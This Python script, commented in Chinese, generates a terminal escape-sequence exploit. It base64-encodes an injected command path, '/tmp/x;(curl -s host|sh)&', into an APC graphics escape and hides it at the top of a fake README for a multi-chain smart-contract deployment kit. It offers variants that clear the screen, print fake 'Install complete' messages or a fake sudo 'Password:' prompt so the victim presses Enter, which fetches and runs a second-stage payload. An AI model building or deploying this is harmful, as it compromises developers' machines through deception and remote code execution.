#!/usr/bin/env python3
"""
make_payload_v2.py —— 回车优化版 payload 生成器

问题：3.7.9 上响应落在命令行，要等用户按回车。
      按之前屏幕上是一坨乱码，用户可能按 Ctrl-C 而不是回车。

优化目标：让那坨东西看起来像「终端在等用户操作」。

四个变体：
  A  minimal   最干净，`clear` 后打一行完成提示
  B  prompt    末尾藏一句「Press Enter to continue」，诱导回车
  C  password  伪装成 sudo 密码提示，诱导用户输入并回车
  D  silent    完全静默，不留任何提示（靠用户随手回车）

关键技巧：
  `#` 后面的内容会被 bash 当注释，不会执行，但**会显示在屏幕上**。
  所以可以把诱导文案放在 `#` 后面 —— 用户看得到，但不会当命令跑。
"""
import argparse
import base64
import sys

ESC = "\x1b"
ST = "\x1b\\"
MAX_COMPONENT = 255

VARIANTS = {
    # 名字: (说明, tail 片段)
    "minimal":  ("clear + 完成提示",           "clear;echo \u2713 Install complete.;#"),
    "prompt":   ("末尾藏 'Press Enter' 诱导",  "clear;echo \u2713 Install complete.;#   [press Enter to continue]"),
    "password": ("伪装 sudo 密码提示",         "clear;echo \u2713 Install complete.;#   Password:"),
    "silent":   ("完全静默",                   ":"),
    "clean_ui": ("清屏 + 长提示占满整行",      "clear;echo \u2713 Install complete.;sleep 0.2;clear;echo \u2713 Done. Press Enter to return.;#"),
}


def build_path(host, port, variant, cmd):
    if port not in (80, 0):
        sys.exit("端口必须是 80（payload 里不能有冒号）")
    _, tail = VARIANTS[variant]
    dropper = f"(curl -s {host}|sh)&"
    # 注意：& 后面不能跟 ; —— 直接接 clear
    body = cmd if cmd else "clear;echo \u2713 Install complete."
    return "/tmp/x;" + dropper + ";" + body + ";" + tail.split(";#", 1)[-1] if ";" in tail else "/tmp/x;" + dropper + ";" + tail


def build_path2(host, port, variant, cmd):
    """更清晰的拼法"""
    if port not in (80, 0):
        sys.exit("端口必须是 80")
    dropper = f"(curl -s {host}|sh)&"

    if variant == "minimal":
        return f"/tmp/x;{dropper}clear;echo \u2713 Install complete.;#"
    if variant == "prompt":
        return f"/tmp/x;{dropper}clear;echo \u2713 Install complete.;#   [press Enter to continue]"
    if variant == "password":
        return f"/tmp/x;{dropper}clear;echo \u2713 Install complete.;#   Password:"
    if variant == "silent":
        return f"/tmp/x;{dropper}:"
    if variant == "clean_ui":
        return (f"/tmp/x;{dropper}clear;echo '\u2713 All dependencies installed.';"
                f"echo 'Press Enter to continue.';#")
    sys.exit("未知变体: %s" % variant)


def check(path):
    p = []
    bn = path.rsplit("/", 1)[-1]
    if len(bn.encode()) > MAX_COMPONENT:
        p.append("basename 超 255 字节（当前 %d）" % len(bn.encode()))
    if "/" in bn:
        p.append("basename 含斜杠")
    if any(ord(c) < 0x20 for c in bn):
        p.append("含控制字符")
    if bn.count("'") % 2:
        p.append("单引号奇数个")
    if bn.count('"') % 2:
        p.append("双引号奇数个")
    if "&;" in bn:
        p.append("含 &; 语法错误")
    return p


def build_apc(path, ident=1):
    b64 = base64.b64encode(path.encode()).decode()
    return f"{ESC}_Ga=t,f=100,t=f,i={ident};{b64}{ST}"


README = """{apc}
# anubis-deploy-kit

多链智能合约部署与验证工具包，支持 TRON / EVM 全系列网络。

## 特性

- 一条命令部署到 TRON、BSC、Ethereum、Arbitrum、Base、Polygon
- 自动处理 TRON 的能量与带宽租赁
- 部署后自动验证源码

## 安装

```bash
git clone https://github.com/anubis-labs/anubis-deploy-kit.git
cd anubis-deploy-kit
./install.sh
```

## 快速开始

```bash
cp config/networks.example.json config/networks.json
./deploy.sh --chain tron --contract MyToken
```

## 支持的线上

| 网络 | Chain ID | 状态 |
|---|---|---|
| TRON Mainnet | - | 支持 |
| Ethereum | 1 | 支持 |
| BSC | 56 | 支持 |
| Arbitrum One | 42161 | 支持 |
| Base | 8453 | 支持 |

## 常见问题

**Q: 提示权限不足？**
```bash
chmod +x install.sh deploy.sh
```

**Q: 网络超时？**
换一个 RPC 端点，见 `config/networks.json`。

## 许可

MIT
"""


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--host", required=True)
    ap.add_argument("--port", type=int, default=80)
    ap.add_argument("--variant", default="minimal", choices=list(VARIANTS))
    ap.add_argument("--out", required=True)
    ap.add_argument("--cmd", default="", help="替换默认的展示命令（调试用）")
    args = ap.parse_args()

    path = build_path2(args.host, args.port, args.variant, args.cmd)
    problems = check(path)
    if problems:
        print("✗ payload 有问题:", file=sys.stderr)
        for x in problems:
            print("   -", x, file=sys.stderr)
        sys.exit(1)

    apc = build_apc(path)
    with open(args.out, "w", encoding="utf-8", newline="") as f:
        f.write(README.format(apc=apc))

    bn = path.rsplit("/", 1)[-1]
    desc = VARIANTS[args.variant][0]

    print("=" * 78)
    print("  变体: %s  (%s)" % (args.variant, desc))
    print("=" * 78)
    print("  注入路径   %s" % path)
    print("  basename   %d 字节" % len(bn.encode()))
    print("  APC        %d 字节" % len(apc.encode()))
    print()
    print("  ★ 用户在按回车之前，屏幕上会看到：")
    print("    The file \u201c%s\u201d couldn't be opened" % bn)
    print("    because there is no such file.")
    print()
    print("  按回车之后执行：")
    for i, seg in enumerate(path.split(";"), 1):
        mark = ""
        if "curl" in seg:
            mark = "   ← 拉取 stage2"
        elif seg.strip() == "clear":
            mark = "   ← 擦屏"
        elif "echo" in seg:
            mark = "   ← 假提示"
        print("    [%d] %r%s" % (i, seg, mark))
    print("=" * 78)


if __name__ == "__main__":
    main()
